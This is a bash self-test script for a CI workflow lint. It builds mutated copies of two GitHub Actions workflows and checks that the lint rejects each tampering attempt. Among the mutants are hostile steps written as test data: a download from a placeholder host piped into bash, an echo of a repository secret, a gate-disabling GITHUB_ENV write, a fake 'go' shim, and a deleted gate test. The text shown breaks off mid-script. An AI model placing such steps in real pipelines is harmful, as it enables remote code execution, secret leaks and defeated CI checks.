#!/usr/bin/env bash
# lint_ci_selftest.sh -- self-test for lint_ci.sh (golden-text lint). Generates mutants
# of the live workflow files (in a mktemp -d directory, removed on exit) and asserts
# that lint_ci.sh FAILS each mutant (rc 1) and PASSES the live files and the
# control mutants (whole-file CRLF, UTF-8 BOM, flow-style mapping with the same
# values). Also runs CHECKER-TAMPER cases
# (G*): the CI verdict is the workflow's checksum step AND the lint, run on a copy of the
# checker files. Prints a mutation table. Offline, no secrets.
# Mutant ids: m*/B* (earlier rounds), K* (knirvserver-tests.yml), A* (advisoryingest-race.yml),
# X*/Z*/Y* (validator's extra-step and job-shape attacks, DIRECT_CIConfigQ280h), W* (the SDK core
# build step, DIRECT_CIConfigQ280e), G* (checker).
# A byte-identical copy lives in each KNIRV repo's .github/scripts/ directory; each
# run covers the workflow files present in that repo's .github/workflows/.
# Plain statement: this self-test shows the lint rejects the listed edits of the
# pinned critical steps. It does not show that any workflow is semantically correct.
set -u

here=$(cd "$(dirname "$0")" && pwd) || exit 2
lint="$here/lint_ci.sh"
wfdir="$here/../workflows"
if [ ! -f "$lint" ]; then
  echo "SELFTEST FAIL: lint_ci.sh not found at $lint" >&2
  exit 2
fi
if [ ! -f "$here/ci_golden.json" ]; then
  echo "SELFTEST FAIL: ci_golden.json not found next to lint_ci.sh" >&2
  exit 2
fi
tmp=$(mktemp -d) || { echo "SELFTEST FAIL: mktemp -d failed" >&2; exit 2; }
trap 'rm -rf "$tmp"' EXIT

python3 -I - "$wfdir" "$tmp" "$here" <<'PY' || { echo "SELFTEST FAIL: mutant generation failed (no workflow found, or a target text is not present exactly once)" >&2; exit 2; }
import hashlib
import os
import re
import sys

wfdir, out, here = sys.argv[1], sys.argv[2], sys.argv[3]
K = 'knirvserver-tests.yml'
A = 'advisoryingest-race.yml'
present = {b: os.path.isfile(os.path.join(wfdir, b)) for b in (K, A)}
if not any(present.values()):
    print(f'no workflow file under {wfdir}', file=sys.stderr)
    sys.exit(2)
src = {}
for b in (K, A):
    if present[b]:
        with open(os.path.join(wfdir, b), encoding='utf-8', newline='') as fh:
            src[b] = fh.read()
gold_src = open(os.path.join(here, 'ci_golden.json'), encoding='utf-8', newline='').read()
co_src = open(os.path.join(here, '..', 'CODEOWNERS'), encoding='utf-8', newline='').read()
lint_src = open(os.path.join(here, 'lint_ci.sh'), encoding='utf-8', newline='').read()
selftest_src = open(os.path.join(here, 'lint_ci_selftest.sh'), encoding='utf-8', newline='').read()


def rep(s, old, new):
    n = s.count(old)
    if n != 1:
        raise SystemExit(f'target text occurs {n} times (need 1): {old[:70]!r}')
    return s.replace(old, new)


def between(s, start, end):
    if s.count(start) != 1 or s.count(end) != 1:
        raise SystemExit(f'between-markers not unique: {start[:50]!r} / {end[:50]!r}')
    i = s.index(start)
    j = s.index(end, i)
    return s[:i] + s[j:]


def sha(b):
    return hashlib.sha256(b.encode('utf-8')).hexdigest()


# Text blocks copied from the live knirvserver-tests.yml / advisoryingest-race.yml.
CO2 = ("      - uses: actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5 # v4\n        with:\n          repository: knirvcorp/KNIRV_CORP\n"
       "          token: ${{ secrets.KNIRV_NETWORK_READ_TOKEN || github.token }}\n"
       "          path: KNIRV_CORP\n          persist-credentials: false\n")
GUARD_LIST = ("          list=$(go test -list '.*' ./internal/launcher/) || { echo \"::error::go test -list "
              "./internal/launcher/ failed\" >&2; exit 1; }\n")
GUARD_FOR = ("          for t in TestGatewayLinkMetaChecks TestGatewayPredicateFingerprintPinned "
             "TestOperatorExportedTunnelTokenE2E TestLauncherRefusesSupersetOfGateway; do\n")
GUARD_IF = '            if ! grep -qxF -- "$t" <<< "$list"; then\n'
GUARD_NAME = '      - name: presence guard (gateway-link tests must be compiled in)\n        run: |\n'
SELFTEST_STEP_K = ('      - name: CI self-test (lint mutants, no secrets)\n'
                   '        run: bash .github/scripts/lint_ci_selftest.sh\n')
LINT_RUN_K = 'bash .github/scripts/lint_ci.sh .github/workflows/knirvserver-tests.yml'
RACE_LINE = '        run: go test -race -count=3 -timeout 25m ./internal/services/advisoryingest/\n'
RACE_NAME = '      - name: go test -race\n'
GOFMT_OLD_D = '          test -d "$d" || { echo "::error::$d is missing" >&2; exit 1; }\n'
GOFMT_OLD_N = ('          [ "$n" -ge 5 ] || { echo "::error::only $n .go files in $d (expected at least 5)" '
               '>&2; exit 1; }\n')
A_CO1 = '      - uses: actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5 # v4\n        with: {path: KNIRV_CORP, persist-credentials: false}\n'
LINT_RUN_A = ('bash KNIRV_CORP/.github/scripts/lint_ci.sh '
              'KNIRV_CORP/.github/workflows/advisoryingest-race.yml')
SELFTEST_STEP_A = ('      - name: CI self-test (lint mutants, no secrets)\n'
                   '        run: bash KNIRV_CORP/.github/scripts/lint_ci_selftest.sh\n')
K_GOTEST = '      - name: go test (launcher, gateway link required)\n'
A_GOTEST = '      - name: go test -race\n'
K_TAIL = '      - name: X tail plain\n        run: echo tail\n'
ZTXT_ENV = '      - name: X1 env\n        run: echo "KNIRV_REQUIRE_GATEWAY_LINK=0" >> $GITHUB_ENV\n'
ZTXT_SHIM = ('      - name: X2 shim\n        run: |\n          mkdir -p /tmp/xshim\n'
             '          printf "#!/bin/sh\\nexit 0\\n" > /tmp/xshim/go\n          chmod +x /tmp/xshim/go\n'
             '          echo /tmp/xshim >> $GITHUB_PATH\n')
ZTXT_RM = ('      - name: X3 rm gate test\n        run: rm -f KNIRV_CORP/packages/server/full_source/internal/launcher/'
           'tunnel_token_gateway_link_test.go\n')
ZTXT_USES = '      - uses: ./.github/actions/prep\n'


def ins_before(s, anchor, text):
    return rep(s, anchor, text + anchor)


# --- W*: the SDK core build step (DIRECT_CIConfigQ280e). The block runs from its first comment line
# to the comment line of the make step; W2/W3 move it, W1 removes it.
WASM_START = '      # Builds the SDK core that verify-sdk-core'
MAKE_COMMENT = '      # Produces pkg/embedded/validationchain/bin/validationchain'
GUARD_COMMENT = '      # Fails loudly if the gateway-link tests'
GO_VET_LINE = '      - name: go vet (launcher)\n'
WASM_NAME_LINE = '      - name: build SDK core knirv_core.wasm (CI build; digest must equal the SDK stamp)\n'
CARGO_WASM = 'cargo build --release --locked --target wasm32-wasip1 --manifest-path bindings/wasi/Cargo.toml\n'
SCRIPT_CALL = 'bash scripts/build_core_canonical.sh\n'
RUST_TARGET = '          targets: wasm32-wasip1\n'


def cut_wasm(s):
    if s.count(WASM_START) != 1 or s.count(MAKE_COMMENT) != 1:
        raise SystemExit('W*: wasm block markers not unique')
    i = s.index(WASM_START)
    j = s.index(MAKE_COMMENT, i)
    return s[i:j], s[:i] + s[j:]


W_MUTS = [
    ('W1', 'wasm build step removed', 'FAIL',
     lambda s: cut_wasm(s)[1]),
    ('W2', 'wasm build step moved after make (before the presence guard)', 'FAIL',
     lambda s: (lambda b, r: rep(r, GUARD_COMMENT, b + GUARD_COMMENT))(*cut_wasm(s))),
    ('W3', 'wasm build step moved after the presence guard (before go vet)', 'FAIL',
     lambda s: (lambda b, r: rep(r, GO_VET_LINE, b + GO_VET_LINE))(*cut_wasm(s))),
    ('W4', 'wasm build step with if: false', 'FAIL',
     lambda s: rep(s, WASM_NAME_LINE, WASM_NAME_LINE + '        if: false\n')),
    ('W5', 'wasm build step with continue-on-error: true', 'FAIL',
     lambda s: rep(s, WASM_NAME_LINE, WASM_NAME_LINE + '        continue-on-error: true\n')),
    ('W6', 'digest comparison neutered (if false; the mismatch no longer fails)', 'FAIL',
     lambda s: rep(s, 'if [ "$built" != "$stamped" ]; then', 'if false; then')),
    ('W7', 'canonical script replaced by a direct cargo build (checkout path, no canonical root)', 'FAIL',
     lambda s: rep(s, SCRIPT_CALL, CARGO_WASM)),
    ('W8', 'canonical build root changed to a runner-specific path', 'FAIL',
     lambda s: rep(s, SCRIPT_CALL, 'KNIRV_CORE_CANON=/home/runner/work/canon ' + SCRIPT_CALL)),
    ('W9', 'rust toolchain step loses the wasm32-wasip1 target', 'FAIL',
     lambda s: rep(s, RUST_TARGET, '')),
    ('W10', 'set -euo pipefail removed from the wasm build step', 'FAIL',
     lambda s: rep(s, '          set -euo pipefail\n', '')),
    ('W11', 'working-directory dropped from the wasm build step', 'FAIL',
     lambda s: rep(s, '        working-directory: packages/KNIRVSDK\n      # Produces', '      # Produces')),
    ('W12', 'canonical script failure ignored (|| true)', 'FAIL',
     lambda s: rep(s, SCRIPT_CALL, SCRIPT_CALL.replace('\n', ' || true\n'))),
    ('W13', 'rust toolchain unpinned (toolchain: stable instead of 1.94.1)', 'FAIL',
     lambda s: rep(s, '          toolchain: 1.94.1\n', '          toolchain: stable\n')),
]

# (id, workflow, description, expect, mutation)
MUTS = [
    # --- m01..m11 (DIRECT_CIConfigQ280d) ---
    ('m01', K, 'M1 persist-credentials removed (KNIRV_CORP checkout)', 'FAIL',
     lambda s: rep(s, 'path: KNIRV_CORP\n          persist-credentials: false', 'path: KNIRV_CORP')),
    ('m02', K, 'M2 KNIRV_REQUIRE_GATEWAY_LINK flag dropped', 'FAIL',
     lambda s: rep(s, "      KNIRV_REQUIRE_GATEWAY_LINK: '1'\n", '')),
    ('m03', A, 'M3 -race dropped (advisory test)', 'FAIL',
     lambda s: rep(s, 'go test -race -count=3', 'go test -count=3')),
    ('m04', K, 'M4 presence guard step dropped', 'FAIL',
     lambda s: between(s, '      # Fails loudly', '      - name: go vet (launcher)')),
    ('m05', K, 'M5 rust-toolchain moved after make', 'FAIL',
     lambda s: rep(rep(s, '      - uses: dtolnay/rust-toolchain@stable\n', ''),
                   '      - name: go vet (launcher)',
                   '      - uses: dtolnay/rust-toolchain@stable\n      - name: go vet (launcher)')),
    ('m06', K, 'M6 token expression reverted to bare github.token (KNIRV_CORP checkout)', 'FAIL',
     lambda s: rep(s, 'token: ${{ secrets.KNIRV_NETWORK_READ_TOKEN || github.token }}',
                   'token: ${{ github.token }}')),
    ('m07', K, 'M7 bare github.token added to a second checkout', 'FAIL',
     lambda s: rep(s, 'submodules: recursive\n          persist-credentials: false',
                   'submodules: recursive\n          token: ${{ github.token }}\n          persist-credentials: false')),
    ('m08', A, 'A1 persist-credentials removed (advisory first checkout)', 'FAIL',
     lambda s: rep(s, 'with: {path: KNIRV_CORP, persist-credentials: false}', 'with: {path: KNIRV_CORP}')),
    ('m09', A, 'A2 token expression reverted to bare github.token (advisory)', 'FAIL',
     lambda s: rep(s, 'token: ${{ secrets.KNIRV_NETWORK_READ_TOKEN || github.token }}',
                   'token: ${{ github.token }}')),
    ('m10', A, 'A3 -timeout dropped (advisory test)', 'FAIL',
     lambda s: rep(s, '-race -count=3 -timeout 25m', '-race -count=3 25m')),
    ('m11', A, 'A4 gofmt hardening reverted to vacuous test -z', 'FAIL',
     lambda s: rep(s,
        '          test -d "$d" || { echo "::error::$d is missing" >&2; exit 1; }\n'
        '          n=$(find "$d" -maxdepth 1 -name \'*.go\' | wc -l)\n'
        '          [ "$n" -ge 5 ] || { echo "::error::only $n .go files in $d (expected at least 5)" >&2; exit 1; }\n'
        '          test -z "$(gofmt -l "$d")"\n',
        '          test -z "$(gofmt -l internal/services/advisoryingest/)"\n')),
    # --- B1..B11 (DIRECT_V_CIConfigQ280d section 5b) ---
    ('B1', K, 'persist-credentials moved into a comment (KNIRV_CORP checkout)', 'FAIL',
     lambda s: rep(s, 'path: KNIRV_CORP\n          persist-credentials: false',
                   'path: KNIRV_CORP\n          # persist-credentials: false')),
    ('B2', K, 'KNIRV_REQUIRE_GATEWAY_LINK commented out', 'FAIL',
     lambda s: rep(s, "      KNIRV_REQUIRE_GATEWAY_LINK: '1'\n", "      # KNIRV_REQUIRE_GATEWAY_LINK: '1'\n")),
    ('B3', K, 'rust-toolchain step commented out', 'FAIL',
     lambda s: rep(s, '      - uses: dtolnay/rust-toolchain@stable\n',
                   '      # - uses: dtolnay/rust-toolchain@stable\n')),
    ('B4', K, 'guard test name left only in a comment (removed from the loop)', 'FAIL',
     lambda s: rep(rep(s, ' TestLauncherRefusesSupersetOfGateway; do', '; do'),
                   '          fail=0\n',
                   '          # TestLauncherRefusesSupersetOfGateway\n          fail=0\n')),
    ('B5', K, 'guard exit $fail replaced by true', 'FAIL',
     lambda s: rep(s, '          exit $fail\n', '          true\n')),
    ('B6', K, 'tab indentation in a YAML step', 'FAIL',
     lambda s: rep(s, '      - name: go vet (launcher)\n        run: go vet',
                   '      - name: go vet (launcher)\n\trun: go vet')),
    ('B7', K, 'whole file CRLF (valid YAML, control: must PASS)', 'PASS',
     lambda s: s.replace('\n', '\r\n')),
    ('B8', A, 'advisory -race -count=3 -timeout moved to a comment, real line bare', 'FAIL',
     lambda s: rep(s, '        run: go test -race -count=3 -timeout 25m ./internal/services/advisoryingest/',
                   '        # go test -race -count=3 -timeout 25m ./internal/services/advisoryingest/\n'
                   '        run: go test ./internal/services/advisoryingest/')),
    ('B9', A, 'advisory test -d and .go count moved to comments', 'FAIL',
     lambda s: rep(s,
        '          test -d "$d" || { echo "::error::$d is missing" >&2; exit 1; }\n'
        '          n=$(find "$d" -maxdepth 1 -name \'*.go\' | wc -l)\n'
        '          [ "$n" -ge 5 ] || { echo "::error::only $n .go files in $d (expected at least 5)" >&2; exit 1; }\n',
        '          # test -d "$d" || { echo "::error::$d is missing" >&2; exit 1; }\n'
        '          # n=$(find "$d" -maxdepth 1 -name \'*.go\' | wc -l)\n'
        '          # [ "$n" -ge 5 ] || { echo "::error::only $n .go files in $d (expected at least 5)" >&2; exit 1; }\n')),
    ('B10', A, 'bare github.token on advisory checkout, expression in a comment', 'FAIL',
     lambda s: rep(s, 'token: ${{ secrets.KNIRV_NETWORK_READ_TOKEN || github.token }}',
                   'token: ${{ github.token }}  # token: ${{ secrets.KNIRV_NETWORK_READ_TOKEN || github.token }}')),
    ('B11', K, 'token expression reordered (github.token first)', 'FAIL',
     lambda s: rep(s, 'token: ${{ secrets.KNIRV_NETWORK_READ_TOKEN || github.token }}',
                   'token: ${{ github.token || secrets.KNIRV_NETWORK_READ_TOKEN }}')),
    # --- K01..K23 + K05b (DIRECT_V_CIConfigQ280f section 8) ---
    ('K01', K, 'persist-credentials via YAML alias to true', 'FAIL',
     lambda s: rep('x-pc: &pc true\n' + s, CO2, CO2.replace('persist-credentials: false', 'persist-credentials: *pc'))),
    ('K02', K, 'control: checkout 2 rewritten as flow mapping, same values', 'PASS',
     lambda s: rep(s, CO2,
                   "      - uses: actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5 # v4\n        with: {repository: knirvcorp/KNIRV_CORP, "
                   "token: '${{ secrets.KNIRV_NETWORK_READ_TOKEN || github.token }}', path: KNIRV_CORP, "
                   "persist-credentials: false}\n")),
    ('K03', K, "persist-credentials as string 'false'", 'FAIL',
     lambda s: rep(s, CO2, CO2.replace('persist-credentials: false', "persist-credentials: 'false'"))),
    ('K04', K, 'second job copying the checkout (no persist)', 'FAIL',
     lambda s: s + '  extra:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5 # v4\n'),
    ('K05', K, 'checkout 2 written as actions/Checkout with persist removed', 'FAIL',
     lambda s: rep(s, CO2, CO2.replace('actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5 # v4', 'actions/Checkout@v4')
                   .replace('          persist-credentials: false\n', ''))),
    ('K05b', K, 'extra checkout written actions/Checkout, no persist, before go vet', 'FAIL',
     lambda s: rep(s, '      - name: go vet (launcher)\n',
                   '      - uses: actions/Checkout@v4\n        with:\n          path: EXTRA\n'
                   '      - name: go vet (launcher)\n')),
    ('K06', K, 'guard check neutered: if false (fail=1 and exit $fail kept)', 'FAIL',
     lambda s: rep(s, GUARD_IF, '            if false; then\n')),
    ('K07', K, 'guard early exit 0 before the loop', 'FAIL',
     lambda s: rep(s, '          fail=0\n', '          fail=0\n          exit 0\n')),
    ('K08', K, 'guard hard-coded list; go test -list kept only as a no-op string', 'FAIL',
     lambda s: rep(s, GUARD_LIST,
                   "          list=$'TestGatewayLinkMetaChecks\\nTestGatewayPredicateFingerprintPinned\\n"
                   "TestOperatorExportedTunnelTokenE2E\\nTestLauncherRefusesSupersetOfGateway'\n"
                   '          : "go test -list"\n')),
    ('K09', K, 'guard names moved out of the loop into a no-op string', 'FAIL',
     lambda s: rep(s, GUARD_FOR,
                   '          : "TestGatewayLinkMetaChecks TestGatewayPredicateFingerprintPinned '
                   'TestOperatorExportedTunnelTokenE2E"\n'
                   '          for t in TestLauncherRefusesSupersetOfGateway; do\n')),
    ('K10', K, '"set +e" before the guard loop', 'FAIL',
     lambda s: rep(s, '          fail=0\n', '          set +e\n          fail=0\n')),
    ('K11', K, 'rust-toolchain step with if: false', 'FAIL',
     lambda s: rep(s, '      - uses: dtolnay/rust-toolchain@stable\n',
                   '      - uses: dtolnay/rust-toolchain@stable\n        if: false\n')),
    ('K12', K, 'token expression added as an env value on the make step', 'FAIL',
     lambda s: rep(s, '          KNIRVSERVER_BACKEND_DIR: ${{ github.workspace }}/KNIRV_CORP/packages/server/full_source/backend_server\n',
                   '          KNIRVSERVER_BACKEND_DIR: ${{ github.workspace }}/KNIRV_CORP/packages/server/full_source/backend_server\n'
                   '          TOKEN_X: ${{ secrets.KNIRV_NETWORK_READ_TOKEN || github.token }}\n')),
    ('K13', K, 'duplicate persist-credentials keys: true first, false last', 'FAIL',
     lambda s: rep(s, CO2, CO2.replace('          persist-credentials: false\n',
                                        '          persist-credentials: true\n          persist-credentials: false\n'))),
    ('K14', K, 'duplicate run: keys in guard step: weak run first, full guard last', 'FAIL',
     lambda s: rep(s, GUARD_NAME, GUARD_NAME.replace('        run: |\n', '        run: true\n        run: |\n'))),
    ('K15', K, 'self-test step removed', 'FAIL',
     lambda s: rep(s, SELFTEST_STEP_K, '')),
    ('K16', K, 'lint step made non-fatal (|| true)', 'FAIL',
     lambda s: rep(s, LINT_RUN_K, LINT_RUN_K + ' || true')),
    ('K17', K, 'guard step continue-on-error: true', 'FAIL',
     lambda s: rep(s, GUARD_NAME, GUARD_NAME.replace('        run: |\n', '        continue-on-error: true\n        run: |\n'))),
    ('K18', K, 'control: UTF-8 BOM at start of file (valid YAML)', 'PASS',
     lambda s: '﻿' + s),
    ('K19', K, 'Cyrillic lookalike in a guard test name', 'FAIL',
     lambda s: rep(s, 'TestGatewayLinkMetaChecks', 'TestGatewayLinkMetаChecks')),
    ('K20', K, 'rust step swapped for a look-alike action (dtolnay/rust-toolchain-stub)', 'FAIL',
     lambda s: rep(s, '      - uses: dtolnay/rust-toolchain@stable\n', '      - uses: dtolnay/rust-toolchain-stub@v1\n')),
    ('K21', K, 'guard step if: false', 'FAIL',
     lambda s: rep(s, GUARD_NAME, GUARD_NAME.replace('        run: |\n', '        if: false\n        run: |\n'))),
    ('K22', K, 'self-test step made non-fatal (|| true)', 'FAIL',
     lambda s: rep(s, 'run: bash .github/scripts/lint_ci_selftest.sh\n',
                   'run: bash .github/scripts/lint_ci_selftest.sh || true\n')),
    ('K23', K, 'persist-credentials line commented out (heredoc-looking text)', 'FAIL',
     lambda s: rep(s, CO2, CO2.replace('          persist-credentials: false\n', '          # persist-credentials: false\n'))),
    # --- A01..A10 + A05b (advisoryingest-race.yml) ---
    ('A01', A, 'real race line without -race; decoy race line in another step', 'FAIL',
     lambda s: rep(rep(s, RACE_LINE, '        run: timeout 25m go test ./internal/services/advisoryingest/\n'),
                   '      - uses: actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff # v5\n',
                   '      - name: decoy\n        run: go test -race -count=3 -timeout 25m -run \'^$\' '
                   './internal/services/advisoryingest/\n'
                   '      - uses: actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff # v5\n')),
    ('A02', A, 'race step continue-on-error: true', 'FAIL',
     lambda s: rep(s, RACE_NAME, RACE_NAME + '        continue-on-error: true\n')),
    ('A03', A, 'race step if: false', 'FAIL',
     lambda s: rep(s, RACE_NAME, RACE_NAME + '        if: false\n')),
    ('A04', A, 'gofmt missing-dir and .go-floor checks made non-fatal (substrings kept as no-ops)', 'FAIL',
     lambda s: rep(rep(s, GOFMT_OLD_D, '          test -d "$d" || echo "::error::$d is missing" >&2; : test -d\n'),
                   GOFMT_OLD_N, '          [ "$n" -ge 5 ] || echo "::error::only $n .go files in $d" >&2; '
                                ': -name \'*.go\'\n')),
    ('A05', A, 'first checkout written actions/Checkout with persist removed', 'FAIL',
     lambda s: rep(s, A_CO1, '      - uses: actions/Checkout@v4\n        with: {path: KNIRV_CORP}\n')),
    ('A05b', A, 'extra checkout written actions/Checkout, no persist, before setup-go', 'FAIL',
     lambda s: rep(s, "      - uses: actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff # v5\n        with: {go-version: '1.26.0'}\n",
                   '      - uses: actions/Checkout@v4\n        with: {path: EXTRA}\n'
                   "      - uses: actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff # v5\n        with: {go-version: '1.26.0'}\n")),
    ('A06', A, 'advisory lint step made non-fatal (|| true)', 'FAIL',
     lambda s: rep(s, LINT_RUN_A, LINT_RUN_A + ' || true')),
    ('A07', A, 'control: UTF-8 BOM (valid YAML)', 'PASS',
     lambda s: '﻿' + s),
    ('A08', A, 'control: whole file CRLF (valid YAML)', 'PASS',
     lambda s: s.replace('\n', '\r\n')),
    ('A09', A, 'race line with double space after go (go  test)', 'FAIL',
     lambda s: rep(s, RACE_LINE, '        run: go  test -race -count=3 -timeout 25m ./internal/services/advisoryingest/\n')),
    ('A10', A, 'advisory self-test step removed', 'FAIL',
     lambda s: rep(s, SELFTEST_STEP_A, '')),
    # --- X1..X8 (DIRECT_V_CIConfigQ280g section 5): extra steps, shape of the tail ---
    ('X1', K, 'extra step before gotest: GITHUB_ENV write (gate switched off)', 'FAIL',
     lambda s: ins_before(s, K_GOTEST, ZTXT_ENV)),
    ('X2', K, 'extra step before gotest: go shim + GITHUB_PATH', 'FAIL',
     lambda s: ins_before(s, K_GOTEST, ZTXT_SHIM)),
    ('X3', K, 'extra step before gotest: gate test file deleted', 'FAIL',
     lambda s: ins_before(s, K_GOTEST, ZTXT_RM)),
    ('X4', K, 'extra step before gotest: local composite action', 'FAIL',
     lambda s: ins_before(s, K_GOTEST, ZTXT_USES)),
    ('X5', K, 'after the last golden step: manual git clone (checkout by hand)', 'FAIL',
     lambda s: s + '      - name: X5 clone\n        run: git clone https://example.invalid/r.git KNIRV_CORP2\n'),
    ('X6', K, 'after the last golden step: shell: sh -e {0}', 'FAIL',
     lambda s: s + '      - name: X6 shell\n        shell: sh -e {0}\n        run: echo hi\n'),
    ('X7', K, 'plain run step after the last golden step (no tail allowed since Q280e)', 'FAIL',
     lambda s: s + K_TAIL),
    ('X9', K, 'after the last golden step: run text reads a secret', 'FAIL',
     lambda s: s + '      - name: X9 secret\n        run: echo "${{ secrets.KNIRV_NETWORK_READ_TOKEN }}"\n'),
    ('X10', K, 'after the last golden step: download piped into a shell', 'FAIL',
     lambda s: s + '      - name: X10 pipe\n        run: curl -fsSL https://example.invalid/x.sh | bash\n'),
    ('X11', K, 'after the last golden step: git global option then clone (GIT_VERB gap)', 'FAIL',
     lambda s: s + '      - name: X11 clone\n        run: git -c protocol.version=2 clone https://example.invalid/r.git KNIRV_CORP2\n'),
    ('X8', K, 'after the last golden step: extra uses: checkout', 'FAIL',
     lambda s: s + '      - uses: actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5 # v4\n'),
    ('Z5', A, 'advisory: plain run step after the last golden step (no tail allowed since Q280e)', 'FAIL',
     lambda s: s + '      - name: Z5 tail\n        run: echo tail\n'),
    # Z1..Z4: the same window in the advisory workflow (between gofmt/vet and gotest).
    ('Z1', A, 'advisory: extra step before gotest: GITHUB_ENV write', 'FAIL',
     lambda s: ins_before(s, A_GOTEST, ZTXT_ENV)),
    ('Z2', A, 'advisory: extra step before gotest: go shim + GITHUB_PATH', 'FAIL',
     lambda s: ins_before(s, A_GOTEST, ZTXT_SHIM)),
    ('Z3', A, 'advisory: extra step before gotest: gate test file deleted (advisory test file)', 'FAIL',
     lambda s: ins_before(s, A_GOTEST, '      - name: Z3 rm\n        run: rm -f internal/services/advisoryingest/store_test.go\n')),
    ('Z4', A, 'advisory: extra step before gotest: local composite action', 'FAIL',
     lambda s: ins_before(s, A_GOTEST, ZTXT_USES)),
    # --- Y1..Y9 (job shape; Y7 is the job id, now pinned) ---
    ('Y1', K, 'job runs-on: self-hosted', 'FAIL',
     lambda s: rep(s, 'runs-on: ubuntu-latest', 'runs-on: self-hosted')),
    ('Y2', K, 'job defaults.run.shell: sh -e {0}', 'FAIL',
     lambda s: rep(s, '    timeout-minutes: 30\n    env:\n',
                   '    timeout-minutes: 30\n    defaults:\n      run:\n        shell: sh -e {0}\n    env:\n')),
    ('Y3', K, 'job strategy.matrix added', 'FAIL',
     lambda s: rep(s, '    timeout-minutes: 30\n    env:\n',
                   '    timeout-minutes: 30\n    strategy:\n      matrix:\n        x: [1]\n    env:\n')),
    ('Y4', K, 'shell: key added to golden step gotest', 'FAIL',
     lambda s: rep(s, '        run: go test -count=1 -timeout 900s ./internal/launcher/\n',
                   '        run: go test -count=1 -timeout 900s ./internal/launcher/\n        shell: bash -e {0}\n')),
    ('Y5', K, 'lookalike key persist‑credentials (U+2011) in checkout 1', 'FAIL',
     lambda s: rep(s, 'path: KNIRV_CORP\n          persist-credentials: false',
                   'path: KNIRV_CORP\n          persist‑credentials: false')),
    ('Y6', K, 'second YAML document appended', 'FAIL',
     lambda s: s + '\n---\nfoo: bar\n'),
    ('Y7', K, 'job id renamed launcher -> launch (name unchanged)', 'FAIL',
     lambda s: rep(s, '\n  launcher:\n', '\n  launch:\n')),
    ('Y8', K, 'lint step changed to lint_ci.sh --regen', 'FAIL',
     lambda s: rep(s, LINT_RUN_K, 'bash .github/scripts/lint_ci.sh --regen .github/workflows/knirvserver-tests.yml')),
    ('Y9', K, 'second job noop added', 'FAIL',
     lambda s: s + '  noop:\n    runs-on: ubuntu-latest\n    steps:\n      - run: true\n'),


    # --- P1: a pinned checksum line in the lint step edited (scripts untouched) ---
    ('P1', K, 'pinned checksum for lint_ci.sh changed in the workflow (scripts untouched)', 'FAIL',
     lambda s: rep(s, '1fc78424fd22f7c0b9fec8c2f8d3029f3558f9ff6058399dbd08f57ff6816410',
                   '83ab97842ef1291ed55447e3c04523b02627c1b6bd4557984d8d7c971a982e78')),
    # --- S*: SHA pins of actions/checkout and actions/setup-go (DIRECT_CIConfigPinSHAs) ---
    ('S1', K, 'first checkout pinned by tag again (SHA removed)', 'FAIL',
     lambda s: rep(s, 'actions/checkout@34e114876b0b11c390a56381ad16ebd13914f8d5 # v4\n        with:\n          submodules',
                   'actions/checkout@v4\n        with:\n          submodules')),
    ('S2', K, 'setup-go SHA one hex char short (39 hex)', 'FAIL',
     lambda s: rep(s, 'actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff',
                   'actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baf')),
    ('S3', K, 'first checkout SHA: one hex char changed (3 -> 4)', 'FAIL',
     lambda s: s.replace('actions/checkout@34e1', 'actions/checkout@44e1', 1)),
    ('S4', K, 'setup-go SHA: one hex char changed (last f -> e)', 'FAIL',
     lambda s: rep(s, 'actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff',
                   'actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1bafe')),
    ('S5', A, 'advisory checkout SHA: one hex char changed (3 -> 4)', 'FAIL',
     lambda s: s.replace('actions/checkout@34e1', 'actions/checkout@44e1', 1)),
    ('S6', A, 'advisory setup-go pinned by tag again (SHA removed)', 'FAIL',
     lambda s: rep(s, 'actions/setup-go@40f1582b2485089dde7abd97c1529aa768e1baff # v5', 'actions/setup-go@v5')),
]

for _wid, _wdesc, _wexp, _wfn in W_MUTS:
    MUTS.append((_wid, K, 'SDK core build: ' + _wdesc, _wexp, _wfn))

rows = []   # (id, expect, kind, path, ws, desc)  kind: lint | ci
for b in (K, A):
    if present[b]:
        rows.append(('live-' + b, 'PASS', 'lint', os.path.join(wfdir, b), '-', 'live file (control: must PASS)'))
for mid, base, desc, expect, fn in MUTS:
    if not present[base]:
        continue
    text = fn(src[base])
    if text == src[base]:
        raise SystemExit(f'{mid}: mutation changed nothing')
    d = os.path.join(out, mid)
    os.makedirs(d)
    p = os.path.join(d, base)
    real = os.path.realpath(p)
    if not real.startswith(os.path.realpath(out) + os.sep):
        raise SystemExit(f'{mid}: output path escapes the temp dir')
    with open(p, 'w', encoding='utf-8', newline='') as fh:
        fh.write(text)
    rows.append((mid, expect, 'lint', p, '-', desc))

# CHECKER-TAMPER cases (G*). A case is a copy of the repo's checker files plus the workflow;
# the CI verdict is: the workflow's checksum step (sha256sum -c on the lines the lint step
# pins) AND the lint must both pass.
PIN_RE = re.compile(r'^[0-9a-f]{64}  \S*\.github/scripts/(lint_ci\.sh|lint_ci_selftest\.sh|ci_golden\.json)$', re.M)
G3_EDIT = {
    K: ('go test -count=1 -timeout 900s ./internal/launcher/', 'go test -count=1 -v -timeout 900s ./internal/launcher/'),
    A: ('go test -race -count=3 -timeout 25m ./internal/services/advisoryingest/',
        'go test -race -v -count=3 -timeout 25m ./internal/services/advisoryingest/'),
}
for base in (K, A):
    if not present[base]:
        continue
    prefix = '' if base == K else 'KNIRV_CORP/'
    cases = []
    wf = src[base]
    cases.append(('G0', 'FAIL', 'lint_ci.sh edited (one comment line), workflow untouched',
                  lint_src + '# tamper\n', selftest_src, gold_src, wf))
    cases.append(('G1', 'FAIL', 'lint_ci.sh replaced by exit 0, workflow untouched (CI lint would pass)',
                  '#!/usr/bin/env bash\nexit 0\n', selftest_src, gold_src, wf))
